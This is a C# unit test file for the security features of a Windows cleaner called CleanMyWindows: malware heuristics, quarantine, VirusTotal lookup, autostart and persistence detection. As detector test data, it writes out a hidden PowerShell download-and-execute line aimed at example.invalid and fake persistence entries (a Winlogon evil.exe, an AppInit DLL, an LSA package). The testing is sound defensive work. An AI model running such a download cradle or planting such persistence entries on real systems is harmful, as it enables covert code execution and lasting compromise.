using System.Net;
using System.Net.Http;
using System.Security.Cryptography;
using System.Text;
using CleanMyWindows.Core.Contracts;
using CleanMyWindows.Core.Models;
using CleanMyWindows.Core.Safety;
using CleanMyWindows.Core.Utilities;
using CleanMyWindows.Platform.Autostart;
using CleanMyWindows.Platform.ContextMenu;
using CleanMyWindows.Platform.Persistence;
using CleanMyWindows.Platform.Security;
using CleanMyWindows.Platform.TasksServices;
using Microsoft.Win32;
using CoreServiceStartMode = CleanMyWindows.Core.Models.ServiceStartMode;

namespace CleanMyWindows.Core.Tests;

public sealed class SecurityTests : IDisposable
{
    private readonly string _sandbox;
    private readonly string _workDir;
    private readonly string _tempSubDir;
    private readonly AppPaths _paths;
    private readonly string _regTestRoot;

    public SecurityTests()
    {
        string id = Guid.NewGuid().ToString("N");
        _sandbox = Path.Combine(Path.GetTempPath(), "cmw-sec-tests-" + id);
        _workDir = Path.Combine(_sandbox, "work");
        _tempSubDir = Path.Combine(Path.GetTempPath(), "cmw-sec-temp-" + id);
        Directory.CreateDirectory(_workDir);
        Directory.CreateDirectory(_tempSubDir);

        _paths = new AppPaths(Path.Combine(_sandbox, "appdata"));
        _regTestRoot = $@"Software\CleanMyWindowsTests\{id}";
    }

    public void Dispose()
    {
        try { Directory.Delete(_sandbox, recursive: true); } catch (IOException) { }
        try { Directory.Delete(_tempSubDir, recursive: true); } catch (IOException) { }
        try
        {
            using var cu = RegistryKey.OpenBaseKey(RegistryHive.CurrentUser, RegistryView.Default);
            cu.DeleteSubKeyTree(_regTestRoot, throwOnMissingSubKey: false);
        }
        catch (Exception) { }
    }

    // =========================================================================
    // MalwareScannerService Tests
    // =========================================================================

    [Fact]
    public async Task MalwareScanner_DetectsKnownMalwareHash_Eicar()
    {
        // Standard EICAR test string (built in two parts to avoid host AV interference on source files)
        string eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";
        string file = Path.Combine(_workDir, "sample.bin");
        await File.WriteAllTextAsync(file, eicar, Encoding.ASCII);

        var scanner = new MalwareScannerService(new SafetyGuard(_paths));
        var hits = await scanner.ScanAsync(MalwareScanMode.Custom, new[] { _workDir });

        var hit = Assert.Single(hits);
        Assert.Equal("EICAR-Test-File", hit.Category);
        Assert.Equal(RiskLevel.Critical, hit.Risk);
        Assert.Equal(file, hit.Path);
    }

    [Fact]
    public async Task MalwareScanner_DetectsDoubleExtension()
    {
        string file = Path.Combine(_workDir, "invoice.pdf.exe");
        await File.WriteAllBytesAsync(file, Encoding.ASCII.GetBytes("MZ_stub_content"));

        var scanner = new MalwareScannerService(new SafetyGuard(_paths));
        var hits = await scanner.ScanAsync(MalwareScanMode.Custom, new[] { _workDir });

        var hit = Assert.Single(hits);
        Assert.Equal(RiskLevel.Critical, hit.Risk);
        Assert.Contains("double extension", hit.Description, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public async Task MalwareScanner_DetectsHighShannonEntropy_AndIgnoresLowEntropyText()
    {
        byte[] uniform = Enumerable.Repeat((byte)'A', 4096).ToArray();
        byte[] random = RandomNumberGenerator.GetBytes(8192);

        Assert.Equal(0d, MalwareScannerService.ComputeShannonEntropy(uniform), precision: 3);
        Assert.True(MalwareScannerService.ComputeShannonEntropy(random) > 7.2);

        string cleanText = Path.Combine(_workDir, "readme.txt");
        string packedExe = Path.Combine(_workDir, "packed.exe");
        await File.WriteAllBytesAsync(cleanText, uniform);
        await File.WriteAllBytesAsync(packedExe, random);

        var scanner = new MalwareScannerService(new SafetyGuard(_paths));
        var hits = await scanner.ScanAsync(MalwareScanMode.Custom, new[] { _workDir });

        var hit = Assert.Single(hits);
        Assert.Equal(packedExe, hit.Path);
        Assert.Contains("entropy", hit.Description, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public async Task MalwareScanner_DetectsUnsignedExecutableInTemp()
    {
        string unsignedExe = Path.Combine(_tempSubDir, "dropper.exe");
        await File.WriteAllBytesAsync(unsignedExe, Encoding.ASCII.GetBytes("not-a-signed-pe"));

        var scanner = new MalwareScannerService(new SafetyGuard(_paths));
        var hits = await scanner.ScanAsync(MalwareScanMode.Custom, new[] { _tempSubDir });

        var hit = Assert.Single(hits);
        Assert.Equal(unsignedExe, hit.Path);
        Assert.Equal(RiskLevel.Caution, hit.Risk);
        Assert.Contains("Unsigned", hit.Description, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public async Task MalwareScanner_DetectsSuspiciousScriptLauncher()
    {
        string script = Path.Combine(_workDir, "update.ps1");
        await File.WriteAllTextAsync(
            script,
            "powershell.exe -WindowStyle Hidden -EncodedCommand SQBFAFgA\nInvoke-Expression (New-Object Net.WebClient).DownloadString('http://example.invalid/x')");

        var scanner = new MalwareScannerService(new SafetyGuard(_paths));
        var hits = await scanner.ScanAsync(MalwareScanMode.Custom, new[] { _workDir });

        var hit = Assert.Single(hits);
        Assert.Equal(RiskLevel.Critical, hit.Risk);
        Assert.Contains("script", hit.Description, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public async Task MalwareScanner_Quarantine_RespectsDryRun_AndRoundTripsWhenLive()
    {
        string file = Path.Combine(_workDir, "suspect.ps1");
        await File.WriteAllTextAsync(file, "Invoke-Expression $payload");
        var item = new ScanItem { Name = "suspect.ps1", Path = file, Category = "Heuristic: Suspicious Script" };

        // Dry-run leaves file on disk
        var dryGuard = new SafetyGuard(_paths) { IsDryRun = true };
        var dryScanner = new MalwareScannerService(dryGuard);
        var dryResult = await dryScanner.QuarantineAsync(new[] { item });
        Assert.True(dryResult.WasDryRun);
        Assert.Equal(1, dryResult.ItemsProcessed);
        Assert.True(File.Exists(file));

        // Live mode moves to quarantine, lists, and restores
        var liveGuard = new SafetyGuard(_paths) { IsDryRun = false };
        var liveScanner = new MalwareScannerService(liveGuard);
        var liveResult = await liveScanner.QuarantineAsync(new[] { item });

        Assert.False(liveResult.WasDryRun);
        Assert.Equal(1, liveResult.ItemsProcessed);
        Assert.False(File.Exists(file));

        var records = await liveScanner.GetQuarantineAsync();
        var record = Assert.Single(records);
        Assert.True(await liveScanner.RestoreAsync(record));
        Assert.True(File.Exists(file));
    }

    [Fact]
    public async Task MalwareScanner_LookupVirusTotal_UsesSecretStoreAndParsesDetections()
    {
        var store = new DpapiSecretStore(_paths);
        string sha = new string('a', 64);

        var scannerNoKey = new MalwareScannerService(new SafetyGuard(_paths), store);
        Assert.Null(await scannerNoKey.LookupVirusTotalAsync(sha));

        await store.SaveAsync(SecretNames.VirusTotalApiKey, "vt-test-key");

        string? seenHeader = null;
        var handler = new StubHttpMessageHandler(req =>
        {
            seenHeader = req.Headers.TryGetValues("x-apikey", out var vals) ? vals.FirstOrDefault() : null;
            const string json = """
                {
                  "data": {
                    "attributes": {
                      "last_analysis_stats": {
                        "malicious": 10,
                        "suspicious": 2,
                        "undetected": 50,
                        "harmless": 8,
                        "timeout": 0
                      }
                    }
                  }
                }
                """;
            return new HttpResponseMessage(HttpStatusCode.OK)
            {
                Content = new StringContent(json, Encoding.UTF8, "application/json"),
            };
        });

        using var http = new HttpClient(handler);
        var scannerWithKey = new MalwareScannerService(new SafetyGuard(_paths), store, http);

        string? vtResult = await scannerWithKey.LookupVirusTotalAsync(sha);

        Assert.Equal("vt-test-key", seenHeader);
        Assert.Equal("12/70", vtResult);
    }

    // =========================================================================
    // AutostartService Tests
    // =========================================================================

    [Fact]
    public void Autostart_StartupApprovedBinaryParsing_MatchesWindowsFormat()
    {
        Assert.True(AutostartService.IsStartupApprovedEnabled(null));
        Assert.True(AutostartService.IsStartupApprovedEnabled(Array.Empty<byte>()));
        Assert.True(AutostartService.IsStartupApprovedEnabled(AutostartService.BuildStartupApprovedBytes(true)));
        Assert.False(AutostartService.IsStartupApprovedEnabled(AutostartService.BuildStartupApprovedBytes(false)));
        Assert.False(AutostartService.IsStartupApprovedEnabled(new byte[] { 0x01, 0, 0, 0 }));
        Assert.Equal(12, AutostartService.BuildStartupApprovedBytes(false).Length);
    }

    [Fact]
    public async Task Autostart_SetEnabledDryRun_AndRemoveSandboxedKey_WithBackup()
    {
        string regPath = $@"HKCU\{_regTestRoot}\Run";
        using (var cu = RegistryKey.OpenBaseKey(RegistryHive.CurrentUser, RegistryView.Default))
        using (var key = cu.CreateSubKey($@"{_regTestRoot}\Run", writable: true))
        {
            key.SetValue("TestStartupApp", @"C:\Tools\testapp.exe --tray");
        }

        var entry = new StartupEntry
        {
            Name = "TestStartupApp",
            Command = @"C:\Tools\testapp.exe --tray",
            Location = StartupLocation.RegistryCurrentUserRun,
            RegistryPath = regPath,
        };

        var dryService = new AutostartService(new SafetyGuard(_paths) { IsDryRun = true });
        var dryToggle = await dryService.SetEnabledAsync(entry, false);
        Assert.True(dryToggle.WasDryRun);
        Assert.Equal(1, dryToggle.ItemsProcessed);

        var liveGuard = new SafetyGuard(_paths) { IsDryRun = false };
        var liveService = new AutostartService(liveGuard);
        var removeResult = await liveService.RemoveAsync(entry);

        Assert.True(removeResult.Success);
        Assert.Equal(1, removeResult.ItemsProcessed);
        Assert.Single(await liveGuard.GetBackupRecordsAsync());

        using var verifyKey = RegistryKey.OpenBaseKey(RegistryHive.CurrentUser, RegistryView.Default)
            .OpenSubKey($@"{_regTestRoot}\Run");
        Assert.Null(verifyKey?.GetValue("TestStartupApp"));
    }

    // =========================================================================
    // TasksAndServicesService Tests
    // =========================================================================

    [Fact]
    public async Task TasksAndServices_ProtectsCoreMicrosoftServices_AndRespectsDryRun()
    {
        Assert.True(TasksAndServicesService.IsProtectedCoreService("RpcSs"));
        Assert.True(TasksAndServicesService.IsProtectedCoreService("WinDefend"));
        Assert.Equal(
            RiskLevel.Critical,
            TasksAndServicesService.ClassifyServiceRisk("EventLog", true, CoreServiceStartMode.Automatic, true, null));
        Assert.Equal(
            RiskLevel.Safe,
            TasksAndServicesService.ClassifyServiceRisk("CustomSignedSvc", false, CoreServiceStartMode.Manual, true, @"C:\Program Files\App\svc.exe"));

        var svc = new TasksAndServicesService(new SafetyGuard(_paths) { IsDryRun = true });

        var coreEntry = new TaskOrServiceEntry
        {
            Kind = TaskOrServiceKind.Service,
            Name = "WinDefend",
            Risk = RiskLevel.Critical,
            IsMicrosoft = true,
        };
        var refused = await svc.SetServiceStartModeAsync(coreEntry, CoreServiceStartMode.Disabled, force: false);
        Assert.False(refused.Success);
        Assert.NotEmpty(refused.Errors);

        var msTask = new TaskOrServiceEntry
        {
            Kind = TaskOrServiceKind.ScheduledTask,
            Name = @"\Microsoft\Windows\Defrag\ScheduledDefrag",
            IsMicrosoft = true,
        };
        var taskRefused = await svc.DeleteTaskAsync(msTask);
        Assert.False(taskRefused.Success);

        var nonCritical = new TaskOrServiceEntry
        {
            Kind = TaskOrServiceKind.Service,
            Name = "CleanMyWindowsNonExistentTestSvc",
            Risk = RiskLevel.Safe,
        };
        var dryOk = await svc.SetServiceStartModeAsync(nonCritical, CoreServiceStartMode.Manual);
        Assert.True(dryOk.Success);
        Assert.True(dryOk.WasDryRun);
        Assert.Equal(1, dryOk.ItemsProcessed);
    }

    // =========================================================================
    // ContextMenuService Tests
    // =========================================================================

    [Fact]
    public async Task ContextMenu_ToggleLegacyDisable_AndDeleteWithBackup()
    {
        string verbSubKey = $@"{_regTestRoot}\shell\OpenWithTest";
        string fullVerbPath = $@"HKCU\{verbSubKey}";
        using (var cu = RegistryKey.OpenBaseKey(RegistryHive.CurrentUser, RegistryView.Default))
        using (var verbKey = cu.CreateSubKey(verbSubKey, writable: true))
        using (var cmdKey = verbKey.CreateSubKey("command", writable: true))
        {
            verbKey.SetValue("MUIVerb", "Open with Test");
            cmdKey.SetValue(null, "\"C:\\Tools\\test.exe\" \"%1\"");
        }

        var entry = new ContextMenuEntry
        {
            Name = "Open with Test",
            RegistryPath = fullVerbPath,
            Scope = ContextMenuScope.AllFiles,
            IsShellExtension = false,
            IsEnabled = true,
        };

        var guard = new SafetyGuard(_paths) { IsDryRun = false };
        var svc = new ContextMenuService(guard);

        var disableResult = await svc.SetEnabledAsync(entry, false);
        Assert.True(disableResult.Success);
        // Service must not mutate ObservableObject properties off-thread; ViewModels update on UI thread.
        Assert.True(entry.IsEnabled);

        using (var check = RegistryKey.OpenBaseKey(RegistryHive.CurrentUser, RegistryView.Default).OpenSubKey(verbSubKey))
        {
            Assert.NotNull(check?.GetValue("LegacyDisable"));
        }

        var enableResult = await svc.SetEnabledAsync(entry, true);
        Assert.True(enableResult.Success);

        using (var check = RegistryKey.OpenBaseKey(RegistryHive.CurrentUser, RegistryView.Default).OpenSubKey(verbSubKey))
        {
            Assert.Null(check?.GetValue("LegacyDisable"));
        }

        var removeResult = await svc.RemoveAsync(entry);
        Assert.True(removeResult.Success);
        Assert.Equal(3, (await guard.GetBackupRecordsAsync()).Count);

        using (var check = RegistryKey.OpenBaseKey(RegistryHive.CurrentUser, RegistryView.Default).OpenSubKey(verbSubKey))
        {
            Assert.Null(check);
        }
    }

    [Fact]
    public void ContextMenu_TryNormalizeGuid_ValidatesFormat()
    {
        Assert.True(ContextMenuService.TryNormalizeGuid("a1b2c3d4-1111-2222-3333-444455556666", out var g));
        Assert.Equal("{A1B2C3D4-1111-2222-3333-444455556666}", g);
        Assert.False(ContextMenuService.TryNormalizeGuid("not-a-guid", out _));
    }

    // =========================================================================
    // PersistenceDetectorService Tests
    // =========================================================================

    [Fact]
    public void Persistence_EvaluatesWinlogonAppInitLsa_WithPlainReasons()
    {
        Assert.Null(PersistenceDetectorService.EvaluateWinlogonShell(@"HKLM\...\Winlogon", "explorer.exe", false));
        var badShell = PersistenceDetectorService.EvaluateWinlogonShell(@"HKLM\...\Winlogon", @"explorer.exe, C:\Temp\evil.exe", false);
        Assert.NotNull(badShell);
        Assert.Equal(RiskLevel.Critical, badShell!.Risk);
        Assert.False(string.IsNullOrWhiteSpace(badShell.Reason));

        string sysUserinit = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), "userinit.exe") + ",";
        Assert.Null(PersistenceDetectorService.EvaluateWinlogonUserinit(@"HKLM\...\Winlogon", sysUserinit, false));
        var badUserinit = PersistenceDetectorService.EvaluateWinlogonUserinit(@"HKLM\...\Winlogon", sysUserinit + @"C:\Temp\backdoor.exe", false);
        Assert.NotNull(badUserinit);
        Assert.Equal(PersistenceMechanism.WinlogonUserinit, badUserinit!.Mechanism);

        var appInit = PersistenceDetectorService.EvaluateAppInitDlls(@"HKLM\...\Windows", @"C:\Temp\hook.dll", 1);
        Assert.NotNull(appInit);
        Assert.Equal(PersistenceMechanism.AppInitDlls, appInit!.Mechanism);
        Assert.Contains("inject", appInit.Reason, StringComparison.OrdinalIgnoreCase);

        var lsaHits = PersistenceDetectorService.EvaluateLsaPackages(
            @"HKLM\SYSTEM\CurrentControlSet\Control\Lsa",
            "Security Packages",
            new[] { "kerberos", "msv1_0", "evil_ssp" }).ToList();
        var lsaHit = Assert.Single(lsaHits);
        Assert.Equal("Security Packages:evil_ssp", lsaHit.Name);
        Assert.Contains("LSASS", lsaHit.Reason, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public async Task Persistence_ScanAndRemoveSandboxedRunKey_BacksUpAndQuarantines()
    {
        string payloadPath = Path.Combine(_tempSubDir, "persist_payload.exe");
        await File.WriteAllBytesAsync(payloadPath, Encoding.ASCII.GetBytes("payload"));

        string subKey = $@"{_regTestRoot}\Run";
        string regPath = $@"HKCU\{subKey}";
        using (var cu = RegistryKey.OpenBaseKey(RegistryHive.CurrentUser, RegistryView.Default))
        using (var key = cu.CreateSubKey(subKey, writable: true))
        {
            key.SetValue("SuspiciousUpdater", $"\"{payloadPath}\" --silent");
        }

        var findings = new List<PersistenceEntry>();
        PersistenceDetectorService.ScanRunKey(regPath, PersistenceMechanism.RunKey, RegistryView.Default, findings, CancellationToken.None);

        var hit = Assert.Single(findings);
        Assert.Equal("SuspiciousUpdater", hit.Name);
        Assert.Equal(RiskLevel.Critical, hit.Risk);
        Assert.True(hit.FileExists);

        var guard = new SafetyGuard(_paths) { IsDryRun = false };
        var detector = new PersistenceDetectorService(guard);
        var removeResult = await detector.RemoveAsync(findings);

        Assert.True(removeResult.Success);
        Assert.Equal(1, removeResult.ItemsProcessed);
        Assert.False(File.Exists(payloadPath));
        Assert.Single(await guard.GetBackupRecordsAsync());
        Assert.Single(await guard.GetQuarantineRecordsAsync());

        using var verifyKey = RegistryKey.OpenBaseKey(RegistryHive.CurrentUser, RegistryView.Default).OpenSubKey(subKey);
        Assert.Null(verifyKey?.GetValue("SuspiciousUpdater"));
    }

    [Fact]
    public void Persistence_SignedAppDataRunEntry_IsFlaggedCautionNotCritical_AndMalformedPathsDoNotThrow()
    {
        Assert.False(MalwareScannerService.IsSuspiciousLocation("powershell -File C:\\Scripts\\run.ps1"));
        Assert.False(MalwareScannerService.IsSuspiciousLocation("http://example.invalid/payload.hta"));

        string localAppData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
        string signedCandidate = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows), "explorer.exe");
        if (File.Exists(signedCandidate) && !string.IsNullOrWhiteSpace(localAppData))
        {
            string appDataSubDir = Path.Combine(localAppData, "CleanMyWindowsSignedTest_" + Guid.NewGuid().ToString("N"));
            Directory.CreateDirectory(appDataSubDir);
            try
            {
                string copiedSigned = Path.Combine(appDataSubDir, "SignedApp.exe");
                File.Copy(signedCandidate, copiedSigned);
                (bool isSigned, _) = AuthenticodeHelper.CheckSignature(copiedSigned);
                if (isSigned)
                {
                    var finding = PersistenceDetectorService.EvaluateCommandPersistence(
                        PersistenceMechanism.RunKey,
                        "SignedApp",
                        @"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
                        $"\"{copiedSigned}\" --background");
                    Assert.NotNull(finding);
                    Assert.Equal(RiskLevel.Caution, finding!.Risk);
                }
            }
            finally
            {
                try { Directory.Delete(appDataSubDir, recursive: true); } catch (IOException) { }
            }
        }
    }

    private sealed class StubHttpMessageHandler : HttpMessageHandler
    {
        private readonly Func<HttpRequestMessage, HttpResponseMessage> _responder;

        public StubHttpMessageHandler(Func<HttpRequestMessage, HttpResponseMessage> responder)
        {
            _responder = responder;
        }

        protected override Task<HttpResponseMessage> SendAsync(HttpRequestMessage request, CancellationToken cancellationToken) =>
            Task.FromResult(_responder(request));
    }
}
